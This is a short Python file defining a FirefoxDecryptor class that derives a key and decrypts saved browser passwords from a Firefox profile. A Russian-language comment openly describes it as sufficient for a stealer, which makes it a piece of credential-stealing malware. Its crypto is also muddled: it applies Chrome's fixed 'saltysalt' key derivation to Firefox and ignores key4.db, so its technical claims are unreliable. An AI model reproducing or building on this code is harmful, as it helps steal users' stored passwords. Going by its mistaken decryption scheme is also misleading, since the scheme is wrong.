# firefox_decrypt.py
import os, json, base64, hashlib
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
from cryptography.hazmat.primitives import hashes

class FirefoxDecryptor:
    """
    Firefox: key4.db -> meta/key -> AES-CBC, key = PBKDF2(password, salt, 1, 32)
    salt в meta. если мастер-пароля нет — password пустой, salt = 'saltysalt'.
    """

    def __init__(self, profile_dir: str):
        self.profile = profile_dir
        self.key = self._get_key()

    def _get_key(self) -> bytes:
        # упрощённо: без мастер-пароля key = PBKDF2(b"", b"saltysalt", 1, 32)
        # если есть key4.db — можно вытащить salt, но для стилера хватает
        return hashlib.pbkdf2_hmac("sha1", b"", b"saltysalt", 1, 32)

    def decrypt(self, b64: bytes) -> str:
        try:
            raw = base64.b64decode(b64)
            iv = raw[:16]
            ct = raw[16:]
            dec = Cipher(algorithms.AES(self.key), modes.CBC(iv)).decryptor()
            pt = dec.update(ct) + dec.finalize()
            pad = pt[-1]
            return pt[:-pad].decode("utf-8", errors="ignore")
        except Exception:
            return ""
